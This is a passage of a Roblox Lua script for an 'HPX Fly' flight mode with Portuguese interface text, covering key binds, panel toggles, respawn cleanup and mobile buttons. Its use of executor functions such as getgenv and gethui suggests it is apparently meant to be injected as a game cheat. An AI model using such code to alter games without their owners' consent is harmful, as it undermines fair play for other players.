				savedSettings.binds.fly = "Unbound"
				FlyController.persistSettings()
			end
			local previousKey = runtime.panelRegisteredFlyKey
			if previousKey and hpxShortcutMap[previousKey.Name] == hpxFlyOwner then
				hpxShortcutMap[previousKey.Name] = nil
			end
			runtime.panelRegisteredFlyKey = nil
			if keyCode then
				hpxShortcutMap[keyCode.Name] = hpxFlyOwner
				runtime.panelRegisteredFlyKey = keyCode
			end
			updatePanelFlyKeyText()
			return true
		end
		local function startFlyServices()
			if runtime.flyServicesStarted or runtime.killed then
				return
			end
			runtime.flyServicesStarted = true
			task.spawn(FlyController.cacheSelectedAnimations)
			task.spawn(FlyController.cacheAllSounds)
			task.spawn(function()
				task.wait(10)
				while not runtime.killed and runtime.hpxFlyEnabled do
					if runtime.checkForUpdate() then
						break
					end
					task.wait(300)
				end
			end)
			task.delay(60, function()
				if runtime.killed or not runtime.hpxFlyEnabled then
					return
				end
				if runtime.guiOpenedOnce or runtime.guiHintShown then
					return
				end
				if runtime.getGuiHintCount() >= runtime.GUI_HINT_MAX_COUNT then
					return
				end
				runtime.guiHintShown = true
				runtime.incrementGuiHintCount()
				pcall(function()
					FlyController.notify(
						"HPX Fly",
						"Nao consegue abrir o painel? Toque nesta notificacao ou pressione "
							.. (FlyController.prettyKeyName(flightConfig.KEY_MENU) .. " para abri-lo."),
						Yg,
						"info",
						8,
						"flying",
						function()
							if not runtime.killed then
								Vg()
							end
						end
					)
				end)
			end)
		end
		local function setPanelFlyEnabled(enabled)
			if runtime.killed then
				return
			end
			runtime.hpxFlyEnabled = enabled == true
			if runtime.panelFlyButton and runtime.panelFlyButton.Parent then
				pcall(function()
					runtime.panelFlyButton.BackgroundColor3 = runtime.hpxFlyEnabled
						and Color3.fromRGB(0, 170, 0)
						or runtime.panelFlyOriginalColor
				end)
			end
			if runtime.hpxFlyEnabled then
				startFlyServices()
				pcall(function()
					FlyController.notify(
						"HPX Fly",
						"Script ativado. Tecla de voo: " .. FlyController.prettyKeyName(flightConfig.KEY_TOGGLE)
							.. ". Ajustes e animacoes: " .. FlyController.prettyKeyName(flightConfig.KEY_MENU) .. ".",
						Yg,
						"success",
						4
					)
				end)
			else
				if flightState.transitioning then
					task.spawn(function()
						while flightState.transitioning and not runtime.killed and not runtime.hpxFlyEnabled do
							task.wait()
						end
						if not runtime.killed and not runtime.hpxFlyEnabled and flightState.flying then
							FlyController.stopFlight()
						end
					end)
				elseif flightState.flying then
					FlyController.stopFlight()
				end
			end
		end
		local function findPanelFlyButton()
			if activationButton and activationButton.Parent then
				return activationButton
			end
			local ownButton
			pcall(function()
				if script and script.Parent and script.Parent:IsA("GuiButton") then
					ownButton = script.Parent
				end
			end)
			if ownButton then
				return ownButton
			end
			local roots = {}
			pcall(function()
				local current = script
				while current do
					if current:IsA("GuiButton") then
						local name = string.lower(current.Name)
						if name == "voarbutton" or name == "flybutton" or name == "voar" or name == "fly" then
							table.insert(roots, current.Parent or current)
							break
						end
					end
					current = current.Parent
				end
			end)
			pcall(function()
				local playerGui = localPlayer:FindFirstChildOfClass("PlayerGui")
				if playerGui then
					table.insert(roots, playerGui)
				end
			end)
			pcall(function()
				if type(gethui) == "function" then
					table.insert(roots, gethui())
				end
			end)
			pcall(function()
				table.insert(roots, game:GetService("CoreGui"))
			end)
			local function findNamedButton(root)
				local bestButton, bestScore
				local descendants = {}
				if root:IsA("GuiButton") then
					table.insert(descendants, root)
				end
				pcall(function()
					for _, descendant in ipairs(root:GetDescendants()) do
						table.insert(descendants, descendant)
					end
				end)
				for _, candidate in ipairs(descendants) do
					if candidate:IsA("GuiButton") then
						local name = string.lower(candidate.Name)
						local label = ""
						if candidate:IsA("TextButton") then
							label = string.lower(candidate.Text)
						end
						local score
						if name == "voarbutton" or (name:find("voar", 1, true) and name:find("button", 1, true)) then
							score = 1
						elseif name == "flybutton" or (name:find("fly", 1, true) and name:find("button", 1, true)) then
							score = 2
						elseif name == "voar" or label:find("voar", 1, true) then
							score = 3
						elseif name == "fly" or label:find("fly", 1, true) then
							score = 4
						end
						if score and (not bestScore or score < bestScore) then
							bestButton, bestScore = candidate, score
						end
					end
				end
				return bestButton
			end
			-- Search the main HPX panel first so similarly named controls in other GUIs
			-- cannot be mistaken for its flight button.
			for _, root in ipairs(roots) do
				local mainFrame
				pcall(function()
					if root.Name == "mainFrame" then
						mainFrame = root
					else
						mainFrame = root:FindFirstChild("mainFrame", true)
					end
				end)
				if mainFrame then
					local candidate = findNamedButton(mainFrame)
					if candidate then
						return candidate
					end
				end
			end
			for _, root in ipairs(roots) do
				local candidate = findNamedButton(root)
				if candidate then
					return candidate
				end
			end
			return nil
		end
		local function findHpxMainFrame()
			local current = runtime.panelFlyButton or findPanelFlyButton()
			while current do
				if current.Name == "mainFrame" and current:IsA("GuiObject") then
					return current
				end
				current = current.Parent
			end
			local roots = {}
			pcall(function()
				local playerGui = localPlayer:FindFirstChildOfClass("PlayerGui")
				if playerGui then
					table.insert(roots, playerGui)
				end
			end)
			pcall(function()
				if type(gethui) == "function" then
					table.insert(roots, gethui())
				end
			end)
			pcall(function()
				table.insert(roots, game:GetService("CoreGui"))
			end)
			for _, root in ipairs(roots) do
				local frame
				pcall(function()
					frame = root:FindFirstChild("mainFrame", true)
				end)
				if frame and frame:IsA("GuiObject") then
					return frame
				end
			end
			return nil
		end
		function runtime.toggleHpxMainPanel()
			local frame = runtime.hpxMainFrame
			if not frame or not frame.Parent then
				frame = findHpxMainFrame()
				runtime.hpxMainFrame = frame
			end
			if not frame then
				return false
			end
			local screenGui = frame:FindFirstAncestorOfClass("ScreenGui")
			if screenGui and not screenGui.Enabled then
				screenGui.Enabled = true
				frame.Visible = true
			else
				frame.Visible = not frame.Visible
			end
			return true
		end
		function runtime.attachPanelFlyControls()
			local button = findPanelFlyButton()
			if not button then return false end
			runtime.panelFlyButton = button
			runtime.panelFlyOriginalColor = startup.originalColor
			runtime.syncPanelFlyKey()
			return true
		end
		function runtime.toggleFlight()
			if not isMainFlyButtonEnabled() or startup.capturing or rg.capturing
				or os.clock() < rg.inputLockUntil or UserInputService:GetFocusedTextBox() then
				return
			end
			if flightState.flying then
				FlyController.stopFlight()
			else
				FlyController.startFlight()
			end
		end
		if startup.cancelled or not activationButton.Parent then return end
		runtime.inputBegan = UserInputService.InputBegan:Connect(function(C, J)
			local mainButtonEnabled = isMainFlyButtonEnabled()
			if not mainButtonEnabled
				or startup.capturing or UserInputService:GetFocusedTextBox() then
				return
			end
			if runtime.handleMenuInput(C) then
				return
			end
			if J then
				return
			end
			if rg.capturing then
				return
			end
			if os.clock() < rg.inputLockUntil then
				return
			end
			local E = C.KeyCode
			if E == Enum.KeyCode.Unknown then
				return
			end
			if E == flightConfig.KEY_TOGGLE then
				if runtime.panelRegisteredFlyKey ~= E
					or hpxShortcutMap[E.Name] ~= hpxFlyOwner then
					return
				end
				runtime.toggleFlight()
				return
			elseif E == flightConfig.KEY_BOOST then
				FlyController.cycleBoost()
			elseif E == flightConfig.KEY_FORWARD then
				movementKeys.F = -1
			elseif E == flightConfig.KEY_BACK then
				movementKeys.B = 1
			elseif E == flightConfig.KEY_LEFT then
				movementKeys.L = -1
			elseif E == flightConfig.KEY_RIGHT then
				movementKeys.R = 1
			elseif E == flightConfig.KEY_UP then
				movementKeys.U = 1
			elseif E == flightConfig.KEY_DOWN then
				movementKeys.D = -1
			elseif flightState.quickTogglesEnabled and E == flightConfig.KEY_QUICK_CRASH then
				flightState.crashEnabled = not flightState.crashEnabled
				FlyController.persistSettings()
				if rg.crashToggleHandle then
					rg.crashToggleHandle.set(flightState.crashEnabled)
				end
				FlyController.notify(
					"Aterrissagens de impacto",
					flightState.crashEnabled and "Ativadas" or "Desativadas",
					hg,
					"info",
					1.5
				)
			elseif flightState.quickTogglesEnabled and E == flightConfig.KEY_QUICK_WALL then
				flightState.wallImpactEnabled = not flightState.wallImpactEnabled
				FlyController.persistSettings()
				if rg.wallToggleHandle then
					rg.wallToggleHandle.set(flightState.wallImpactEnabled)
				end
				FlyController.notify(
					"Impactos na parede",
					flightState.wallImpactEnabled and "Ativados" or "Desativados",
					hg,
					"info",
					1.5
				)
			elseif flightState.quickTogglesEnabled and E == flightConfig.KEY_QUICK_FP then
				flightState.fpWanted = not flightState.fpWanted
				if rg.firstPersonToggle then rg.firstPersonToggle.set(flightState.fpWanted) end
				if flightState.fpWanted then
					if flightState.flying then
						FlyController.enterFirstPerson()
					else
						FlyController.notify(
							"Primeira pessoa",
							"Funciona apenas durante o voo e sera ativada assim que voce decolar.",
							Yg,
							"info",
							3
						)
					end
				else
					FlyController.exitFirstPerson()
				end
			end
		end)
		runtime.inputEnded = UserInputService.InputEnded:Connect(function(U)
			if runtime.killed then
				return
			end
			-- Always release movement, even when a menu or text box consumed key-up.
			local J = U.KeyCode
			if J == Enum.KeyCode.Unknown then
				return
			end
			if J == flightConfig.KEY_FORWARD then
				movementKeys.F = 0
			elseif J == flightConfig.KEY_BACK then
				movementKeys.B = 0
			elseif J == flightConfig.KEY_LEFT then
				movementKeys.L = 0
			elseif J == flightConfig.KEY_RIGHT then
				movementKeys.R = 0
			elseif J == flightConfig.KEY_UP then
				movementKeys.U = 0
			elseif J == flightConfig.KEY_DOWN then
				movementKeys.D = 0
			end
		end)
		function FlyController.onDied()
			if runtime.killed then
				return
			end
			if flightState.isDead then
				return
			end
			flightState.isDead = true
			if xg then
				xg:Disconnect()
				xg = nil
			end
			flightState.flying = false
			FlyController.stopGear5Aura()
			FlyController.stopSubaruAura()
			FlyController.clearSubaruStairs()
			flightState.transitioning = false
			flightState.isCharging = false
			FlyController.updateBoostLevel(0)
			flightState.speedScale = 1
			movementKeys.F = 0
			movementKeys.B = 0
			movementKeys.L = 0
			movementKeys.R = 0
			movementKeys.U = 0
			movementKeys.D = 0
			for U = #x, 1, -1 do
				pcall(function()
					x[U]:Disconnect()
				end)
				table.remove(x, U)
			end
			local C = flightState.isFirstPerson
			if firstPersonState.conn then
				firstPersonState.conn:Disconnect()
				firstPersonState.conn = nil
			end
			if firstPersonState.mouseConn then
				firstPersonState.mouseConn:Disconnect()
				firstPersonState.mouseConn = nil
			end
			if firstPersonState.enforceConn then
				firstPersonState.enforceConn:Disconnect()
				firstPersonState.enforceConn = nil
			end
			flightState.isFirstPerson = false
			if C then
				pcall(function()
					FlyController.tweenOutOfFirstPerson(function()
						pcall(function()
							local U = workspace.CurrentCamera
							U.CameraType = firstPersonState.savedCameraType or Enum.CameraType.Custom
							U.CameraSubject = firstPersonState.savedCameraSubject or humanoid
						end)
					end)
				end)
			end
			FlyController.destroyPhysics()
			FlyController.stopSpeedLines()
			FlyController.stopShake()
			FlyController.stopFpShakeLoop()
			FlyController.stopMotionBlur()
			FlyController.stopSounds()
			FlyController.stopCrashWatcher()
			Kg()
			runtime.stopFootTracker()
			zg.locked = false
			Sg.locked = false
			for U, C in ipairs(bg) do
				pcall(function()
					C.Enabled = true
				end)
			end
			bg = {}
			for U, C in ipairs(Ig) do
				pcall(function()
					C.part.CanCollide = C.wasCanCollide
				end)
			end
			Ig = {}
			FlyController.cleanupIdlePlayback()
			FlyController.destroyFlash()
			FlyController.restoreCharacterParts()
			pcall(function()
				workspace.CurrentCamera.CameraType = Enum.CameraType.Custom
				workspace.CurrentCamera.FieldOfView = flightConfig.FOV_BASE
			end)
			flightState.currentFOV = flightConfig.FOV_BASE
		end
		function FlyController.connectDeath()
			humanoid.Died:Connect(FlyController.onDied)
		end
		FlyController.connectDeath()
		runtime.charAdded = localPlayer.CharacterAdded:Connect(function(C)
			if runtime.killed then
				return
			end
			if firstPersonState.conn then
				firstPersonState.conn:Disconnect()
				firstPersonState.conn = nil
			end
			if firstPersonState.mouseConn then
				firstPersonState.mouseConn:Disconnect()
				firstPersonState.mouseConn = nil
			end
			if firstPersonState.enforceConn then
				firstPersonState.enforceConn:Disconnect()
				firstPersonState.enforceConn = nil
			end
			FlyController.stopGear5Aura()
			FlyController.stopSubaruAura()
			FlyController.clearSubaruStairs()
			cameraShakeState.shakeUntil = 0
			flightState.isFirstPerson = false
			FlyController.restoreCharacterParts()
			pcall(function()
				workspace.CurrentCamera.CameraType = Enum.CameraType.Custom
			end)
			character = C
			humanoid = C:WaitForChild("Humanoid")
			rootPart = C:WaitForChild("HumanoidRootPart")
			animator = humanoid:WaitForChild("Animator")
			pcall(function()
				workspace.CurrentCamera.CameraSubject = humanoid
				workspace.CurrentCamera.FieldOfView = flightConfig.FOV_BASE
			end)
			flightState.flying = false
			flightState.transitioning = false
			FlyController.updateBoostLevel(0)
			flightState.speedScale = 1
			flightState.wasMoving = false
			flightState.isCharging = false
			flightState.currentFOV = flightConfig.FOV_BASE
			flightState.isFirstPerson = false
			flightState.isDead = false
			flightState.fpYaw = 0
			flightState.fpPitch = 0
			g.active = nil
			g.replicated = nil
			g.lastTiltDir = 0
			runtime.replicatedIdleAnimInstance = nil
			firstPersonState.conn = nil
			firstPersonState.mouseConn = nil
			firstPersonState.hidden = {}
			Sg.locked = false
			zg.locked = false
			bg = {}
			Ig = {}
			if xg then
				xg:Disconnect()
				xg = nil
			end
			FlyController.stopSpeedLines()
			FlyController.stopShake()
			FlyController.stopFpShakeLoop()
			FlyController.stopMotionBlur()
			FlyController.stopSounds()
			FlyController.destroyFlash()
			FlyController.stopCrashWatcher()
			Kg()
			runtime.stopFootTracker()
			for U, C in ipairs(x) do
				pcall(function()
					C:Disconnect()
				end)
			end
			x = {}
			FlyController.destroyPhysics()
			FlyController.connectDeath()
		end)
		runtime.destroyGuis = function()
			local U = {}
			pcall(function()
				if gethui then
					table.insert(U, gethui())
				end
			end)
			pcall(function()
				table.insert(U, game:GetService("CoreGui"))
			end)
			pcall(function()
				local C = localPlayer:FindFirstChildOfClass("PlayerGui")
				if C then
					table.insert(U, C)
				end
			end)
			local C = {
				IFlyMenu = true,
				IFlyNotify = true,
				IFlyFlash = true,
				IFlyAnnouncement = true,
			}
			for U, J in ipairs(U) do
				pcall(function()
					for U, J in ipairs(J:GetChildren()) do
						if C[J.Name] then
							J:Destroy()
						end
					end
				end)
			end
		end
		runtime.cleanup = function()
			if runtime.killed then
				return
			end
			runtime.killed = true
			FlyController.stopGear5Aura()
			FlyController.stopSubaruAura()
			FlyController.clearSubaruStairs()
			runtime.guiOpen = false
			runtime.hpxCapturingFlyKey = false
			pcall(function()
				if runtime.panelFlyCaptureConnection then
					runtime.panelFlyCaptureConnection:Disconnect()
					runtime.panelFlyCaptureConnection = nil
				end
				local keyCode = runtime.panelRegisteredFlyKey
				if keyCode and hpxShortcutMap[keyCode.Name] == hpxFlyOwner then
					hpxShortcutMap[keyCode.Name] = nil
				end
				if runtime.panelFlyButton and runtime.panelFlyButton.Parent then
					runtime.panelFlyButton.BackgroundColor3 = runtime.panelFlyOriginalColor
				end
			end)
			flightState.flying = false
			flightState.transitioning = false
			flightState.isFirstPerson = false
			for U, C in ipairs({ "inputBegan", "inputEnded", "charAdded", "panelFlyKeyInputConnection", "panelFlyClickConnection" }) do
				pcall(function()
					if runtime[C] then
						runtime[C]:Disconnect()
					end
				end)
			end
			pcall(function()
				if firstPersonState.conn then
					firstPersonState.conn:Disconnect()
					firstPersonState.conn = nil
				end
			end)
			pcall(function()
				if firstPersonState.mouseConn then
					firstPersonState.mouseConn:Disconnect()
					firstPersonState.mouseConn = nil
				end
			end)
			pcall(function()
				if firstPersonState.enforceConn then
					firstPersonState.enforceConn:Disconnect()
					firstPersonState.enforceConn = nil
				end
			end)
			pcall(FlyController.stopShake)
			pcall(FlyController.stopFpShakeLoop)
			pcall(FlyController.stopSpeedLines)
			pcall(FlyController.stopMotionBlur)
			pcall(FlyController.stopSounds)
			pcall(FlyController.stopCrashWatcher)
			pcall(Kg)
			pcall(runtime.stopFootTracker)
			pcall(function()
				if runtime.footTrackerPart then
					runtime.footTrackerPart:Destroy()
					runtime.footTrackerPart = nil
				end
			end)
			pcall(FlyController.cleanupIdlePlayback)
			pcall(function()
				if runtime.replicatedIdleAnimInstance then
					runtime.replicatedIdleAnimInstance:Destroy()
					runtime.replicatedIdleAnimInstance = nil
				end
			end)
			pcall(function()
				if xg then
					xg:Disconnect()
					xg = nil
				end
			end)
			pcall(FlyController.removeRagdoll)
			for U = #x, 1, -1 do
				pcall(function()
					x[U]:Disconnect()
				end)
				table.remove(x, U)
			end
			pcall(FlyController.destroyPhysics)
			pcall(FlyController.destroyFlash)
			pcall(FlyController.restoreCharacterParts)
			pcall(function()
				if character then
					for U, C in ipairs(character:GetDescendants()) do
						if C:IsA("BasePart") then
							pcall(function()
								C.CanCollide = true
							end)
						end
					end
				end
			end)
			pcall(function()
				if humanoid and humanoid.Parent then
					humanoid.WalkSpeed = 16
					humanoid.JumpPower = 50
					humanoid.PlatformStand = false
					humanoid.AutoRotate = true
				end
			end)
			pcall(FlyController.restoreHumanoidStates)
			pcall(function()
				local U = workspace.CurrentCamera
				U.CameraType = Enum.CameraType.Custom
				U.FieldOfView = flightConfig.FOV_BASE
				if humanoid and humanoid.Parent then
					U.CameraSubject = humanoid
				end
			end)
			runtime.destroyGuis()
			pcall(function()
				local U = (getgenv and getgenv()) or _G
				if U.INVINCIBLE_FLY_CLEANUP == runtime.cleanup then
					U.INVINCIBLE_FLY_RUNNING = false
					U.INVINCIBLE_FLY_CLEANUP = nil
					U.INVINCIBLE_FLY_OPEN_PANEL = nil
					U.AlreadyRunningInvincibleFly = nil
				end
			end)
		end
		pcall(function()
			local C = (getgenv and getgenv()) or _G
			if type(C.INVINCIBLE_FLY_CLEANUP) == "function" then
				local ok, message = pcall(C.INVINCIBLE_FLY_CLEANUP)
				if not ok then
					warn("[Hpxfly] Falha ao encerrar a instancia anterior: " .. tostring(message))
				end
			end
			C.INVINCIBLE_FLY_CLEANUP = runtime.cleanup
			C.INVINCIBLE_FLY_OPEN_PANEL = runtime.openPanel
			C.AlreadyRunningInvincibleFly = function()
				pcall(function()
					FlyController.notify("HPX Fly", "O painel ja esta em execucao.", yg, "error", 3)
				end)
			end
			C.INVINCIBLE_FLY_RUNNING = true
		end)
		local attached, message = pcall(runtime.attachPanelFlyControls)
		if not attached or not message then
			runtime.cleanup()
			error("[Hpxfly] Falha ao conectar o botao Voar: " .. tostring(message))
		end
		startup.canBindKey = function(key)
			if key == flightConfig.KEY_TOGGLE or key == flightConfig.KEY_MENU then return false end
			for _, name in ipairs(i) do
				if flightConfig[name] == key then return false end
			end
			for _, bind in ipairs(n) do
				if flightConfig[bind.cfg] == key then return false end
			end
			return true
		end
		startup.onKeyChanged = FlyController.persistSettings
		startup.applyEnabled = setPanelFlyEnabled
		setPanelFlyEnabled(startup.enabled)
		startup.toggleFlight = runtime.toggleFlight
		startup.toggleFlyMenu = runtime.toggleFlyMenu
		startup.cycleMobileBoost = function()
			if isMainFlyButtonEnabled() then
				FlyController.cycleBoost(3)
			end
		end
		return runtime.cleanup
	end

	-- Only this small click listener runs when the HPX panel opens.
	local environment = (getgenv and getgenv()) or _G
	local previousStartup = environment.INVINCIBLE_FLY_BOOTSTRAP
	if type(previousStartup) == "table" and type(previousStartup.cancel) == "function" then
		previousStartup.cancel()
	end
	if type(environment.INVINCIBLE_FLY_CLEANUP) == "function" then
		local ok, message = pcall(environment.INVINCIBLE_FLY_CLEANUP)
		if not ok then
			warn("[Hpxfly] Falha ao encerrar a instancia anterior: " .. tostring(message))
		end
	end
	environment.INVINCIBLE_FLY_RUNNING = false

	local startup = { cancelled = false, loading = false, enabled = false, connections = {} }
	environment.INVINCIBLE_FLY_BOOTSTRAP = startup
	function startup.cancel()
		startup.cancelled = true
		startup.enabled = false
		if startup.setFlyKeyGate then
	        startup.setFlyKeyGate(false)
		end
		if startup.activationButton and startup.activationButton.Parent then
			pcall(function()
				startup.activationButton:SetAttribute("HPXFlyEnabled", false)
			end)
		end
		for _, connection in ipairs(startup.connections) do
			connection:Disconnect()
		end
		startup.connections = {}
		if startup.cleanup then
			startup.cleanup()
			startup.cleanup = nil
		end
		if startup.cleanupMobile then
			pcall(startup.cleanupMobile)
			startup.cleanupMobile = nil
		end
		if environment.INVINCIBLE_FLY_BOOTSTRAP == startup then
			environment.INVINCIBLE_FLY_BOOTSTRAP = nil
		end
	end

	local function isFlyActivationButton(candidate)
		if not candidate or not candidate:IsA("GuiButton") then
			return false
		end
		local name = string.lower(candidate.Name):gsub("%s+", "")
		if name == "voarbutton" or name == "flybutton" or name == "voar" or name == "fly" then
			return true
		end
		local label = candidate:IsA("TextButton") and candidate.Text or ""
		if label == "" then
			local textLabel = candidate:FindFirstChildWhichIsA("TextLabel", true)
			label = textLabel and textLabel.Text or ""
		end
		label = string.lower(label):gsub("%s+", "")
		return label == "voar" or label == "fly"
	end

	local function findActivationButton()
		if script and isFlyActivationButton(script.Parent) then
			return script.Parent
		end
		local roots = {}
		local player = game:GetService("Players").LocalPlayer
		if player then
			local playerGui = player:FindFirstChildOfClass("PlayerGui")
			if playerGui then
				table.insert(roots, playerGui)
			end
		end
		pcall(function()
			if type(gethui) == "function" then
				table.insert(roots, gethui())
			end
			table.insert(roots, game:GetService("CoreGui"))
		end)
		-- Prefer a button with an explicit fly name over a label match.
		for _, root in ipairs(roots) do
			for _, candidate in ipairs(root:GetDescendants()) do
				local name = string.lower(candidate.Name)
				if candidate:IsA("GuiButton") and (name == "voarbutton" or name == "flybutton") then
					return candidate
				end
			end
		end
		for _, root in ipairs(roots) do
			for _, candidate in ipairs(root:GetDescendants()) do
				if isFlyActivationButton(candidate) then
					return candidate
				end
			end
		end
	end

	local function bindActivationButton(button)
		local inputService = game:GetService("UserInputService")
		local contextActionService = game:GetService("ContextActionService")
		local localPlayer = game:GetService("Players").LocalPlayer
		if not localPlayer then
			warn("[Hpxfly] LocalPlayer ainda nao esta disponivel; botoes mobile nao foram criados")
			return
		end
		local flyKeyGateName = "HPX_FlyDisabled_FKey"
		local flyKeyGateBound = false
		_G.HPX_Atalhos = _G.HPX_Atalhos or {}
		startup.activationButton = button
		pcall(function()
			button.Active = true
			button.Selectable = true
		end)
		pcall(function()
			button:SetAttribute("HPXFlyEnabled", false)
		end)
		startup.originalColor = button.BackgroundColor3
		local function connect(signal, callback)
			table.insert(startup.connections, signal:Connect(callback))
		end
		local function setFlyKeyGate(blocked)
			if blocked then
				if flyKeyGateBound then return end
				contextActionService:BindActionAtPriority(
					flyKeyGateName,
					function()
						return Enum.ContextActionResult.Sink
					end,
					false,
					10000,
					Enum.KeyCode.F
				)
				flyKeyGateBound = true
			else
				contextActionService:UnbindAction(flyKeyGateName)
				flyKeyGateBound = false
			end
		end
		startup.setFlyKeyGate = setFlyKeyGate
		local mobileGui
		local function updateButton()
			if button.Parent then
				setFlyKeyGate(not startup.enabled)
				button:SetAttribute("HPXFlyEnabled", startup.enabled == true)
				button.BackgroundColor3 = startup.enabled and Color3.fromRGB(0, 170, 0) or startup.originalColor
			end
			if mobileGui and mobileGui.Parent then
				-- Os controles extras so aparecem quando o botao principal fica verde
				-- e o dispositivo esta usando entrada de toque, como o atalho do menu.
				mobileGui.Enabled = startup.enabled == true and isTouchInput(inputService)
			end
		end
		local pendingMobileActions = {}
		local function runMobileAction(name)
			if startup.cancelled or not startup.enabled then return end
			local action = startup[name]
			if action then
				action()
			elseif startup.loading then
				pendingMobileActions[name] = not pendingMobileActions[name]
			end
		end
		local function toggle(source)
			if startup.cancelled then
				return
			end
			startup.enabled = not startup.enabled
			if not startup.enabled then table.clear(pendingMobileActions) end
			updateButton()
			if startup.applyEnabled then
				startup.applyEnabled(startup.enabled)
				return
			end
			if startup.loading or not startup.enabled then
				return
			end
			startup.loading = true
			task.defer(function()
				if startup.cancelled or not button.Parent or not startup.enabled then
					startup.loading = false
					return
				end
				local ok, result = xpcall(function()
					return initializeFly(button, startup)
				end, debug.traceback)
				startup.loading = false
				if startup.cancelled then
					if ok and type(result) == "function" then result() end
					return
				end
				if ok and result then
					startup.cleanup = type(result) == "function" and result or nil
					local pendingFlight = pendingMobileActions.toggleFlight
					local pendingMenu = pendingMobileActions.toggleFlyMenu
					table.clear(pendingMobileActions)
					if pendingFlight then task.defer(runMobileAction, "toggleFlight") end
					if pendingMenu then task.defer(runMobileAction, "toggleFlyMenu") end
				else
					table.clear(pendingMobileActions)
					startup.enabled = false
					updateButton()
					if not ok then
						warn("[Hpxfly] Nao foi possivel iniciar o voo:\n" .. tostring(result))
					end
				end
			end)
		end
		local function destroyOldMobileGui()
			local roots = {}
			local playerGui = localPlayer:FindFirstChildOfClass("PlayerGui")
			if playerGui then
				table.insert(roots, playerGui)
			end
			pcall(function()
				if type(gethui) == "function" then
					table.insert(roots, gethui())
				end
			end)
			pcall(function()
				table.insert(roots, game:GetService("CoreGui"))
			end)
			for _, root in ipairs(roots) do
				pcall(function()
					local old = root:FindFirstChild("HPXFlyMobileControls")
					if old then
						old:Destroy()
					end
				end)
			end
		end
		local function makeMobileButton(parent, name, imageId)
			local control = Instance.new("TextButton")
			control.Name = name
			control.AnchorPoint = Vector2.new(0.5, 0.5)
			control.Size = UDim2.fromScale(0, 0)
			control.BackgroundColor3 = Color3.fromRGB(245, 245, 245)
			control.BorderSizePixel = 0
			control.AutoButtonColor = true
			control.Active = true
			control.Text = ""
			control.Parent = parent
			local corner = Instance.new("UICorner")
			corner.CornerRadius = UDim.new(0.5, 0)
			corner.Parent = control
			local stroke = Instance.new("UIStroke")
			stroke.Name = "Borda"
			stroke.Color = Color3.fromRGB(8, 8, 8)
			stroke.Thickness = 2
			stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
			stroke.Parent = control

			local badge = Instance.new("Frame")
			badge.Name = "FundoDoIcone"
			badge.AnchorPoint = Vector2.new(0.5, 0.5)
			badge.Position = UDim2.fromScale(0.5, 0.5)
			badge.Size = UDim2.fromScale(0.76, 0.76)
			badge.BackgroundTransparency = 1
			badge.BorderSizePixel = 0
			badge.Parent = control
			local badgeCorner = Instance.new("UICorner")
			badgeCorner.CornerRadius = UDim.new(0.5, 0)
			badgeCorner.Parent = badge

			if imageId then
				local icon = Instance.new("ImageLabel")
				icon.Name = "Icone"
				icon.AnchorPoint = Vector2.new(0.5, 0.5)
				icon.Position = UDim2.fromScale(0.5, 0.5)
				icon.Size = UDim2.fromScale(0.86, 0.86)
				icon.BackgroundTransparency = 1
				icon.Image = imageId
				icon.ScaleType = Enum.ScaleType.Fit
				icon.Parent = badge
			end
			return control, badge, stroke
		end
		local function setupMobileControls()
			destroyOldMobileGui()
			local playerGui = localPlayer:FindFirstChildOfClass("PlayerGui")
				or localPlayer:WaitForChild("PlayerGui", 10)
			if not playerGui then
				warn("[Hpxfly] PlayerGui nao encontrado; botoes mobile nao foram criados")
				return
			end
			if startup.cancelled or not button.Parent then return end
			mobileGui = Instance.new("ScreenGui")
			mobileGui.Name = "HPXFlyMobileControls"
			mobileGui.DisplayOrder = 10000
			mobileGui.ScreenInsets = Enum.ScreenInsets.CoreUISafeInsets
			mobileGui.SafeAreaCompatibility = Enum.SafeAreaCompatibility.None
			mobileGui.ClipToDeviceSafeArea = true
			mobileGui.ResetOnSpawn = false
			mobileGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
			mobileGui.Enabled = false
			local jumpConnections = {}
			startup.cleanupMobile = function()
				for _, connection in ipairs(jumpConnections) do connection:Disconnect() end
				startup.onBoostLevelChanged = nil
				if mobileGui then
					mobileGui:Destroy()
					mobileGui = nil
				end
			end
			local parented = pcall(function()
				mobileGui.Parent = playerGui
			end)
			if not parented or not mobileGui.Parent then
				local fallback
				pcall(function()
					if type(gethui) == "function" then
						fallback = gethui()
					end
				end)
				fallback = fallback or game:GetService("CoreGui")
				parented = pcall(function()
					mobileGui.Parent = fallback
				end)
			end
			if not parented or not mobileGui.Parent then
				mobileGui:Destroy()
				mobileGui = nil
				return
			end
			local bounds = Instance.new("Frame")
			bounds.Name = "LimitesDaTela"
			bounds.BackgroundTransparency = 1
			bounds.Size = UDim2.fromScale(1, 1)
			bounds.Active = false
			bounds.Parent = mobileGui

			local hudEditing = false
			local editRevision = 0
			local jumpButton
			local shortcutLayouts = {}
			local function jumpLayout(slot, size, diameter)
				local compactScreen = math.min(size.X, size.Y) <= 500
				local fallbackSize = compactScreen and 70 or 120
				local jumpSize = Vector2.new(fallbackSize, fallbackSize)
				local jumpCenter = Vector2.new(
					size.X - fallbackSize + 10,
					size.Y - fallbackSize * 0.5 - (compactScreen and 20 or fallbackSize * 0.75)
				)
				if jumpButton and jumpButton.AbsoluteSize.X > 0 and jumpButton.AbsoluteSize.Y > 0 then
					jumpSize = jumpButton.AbsoluteSize
					jumpCenter = jumpButton.AbsolutePosition - bounds.AbsolutePosition + jumpSize * 0.5
				end
				local gap = 9
				local step = diameter + gap
				local top = jumpCenter.Y - (jumpSize.Y + diameter) * 0.5 - gap
				local side = (jumpSize.X + diameter) * 0.5 + gap
				local flyX = math.min(jumpCenter.X + step * 0.32, size.X - diameter * 0.5 - 8)
				if slot == "gear" then
					return Vector2.new(flyX - step, top)
				elseif slot == "fly" then
					return Vector2.new(flyX, top)
				elseif slot == "boost" then
					return Vector2.new(jumpCenter.X - side, jumpCenter.Y)
				end
				if size.Y > size.X then
					return Vector2.new(flyX - 2 * step, top)
				end
				return Vector2.new(flyX, top - step)
			end
			local function layoutShortcuts()
				for _, layout in ipairs(shortcutLayouts) do layout() end
			end
			local function refreshJumpButton()
				if not mobileGui or not mobileGui.Parent then return end
				local touchGui = playerGui:FindFirstChild("TouchGui")
				local candidate = touchGui and touchGui:FindFirstChild("JumpButton", true)
				if not candidate then
					local touchFrame = playerGui:FindFirstChild("TouchControlFrame", true)
					candidate = touchFrame and touchFrame:FindFirstChild("JumpButton", true)
				end
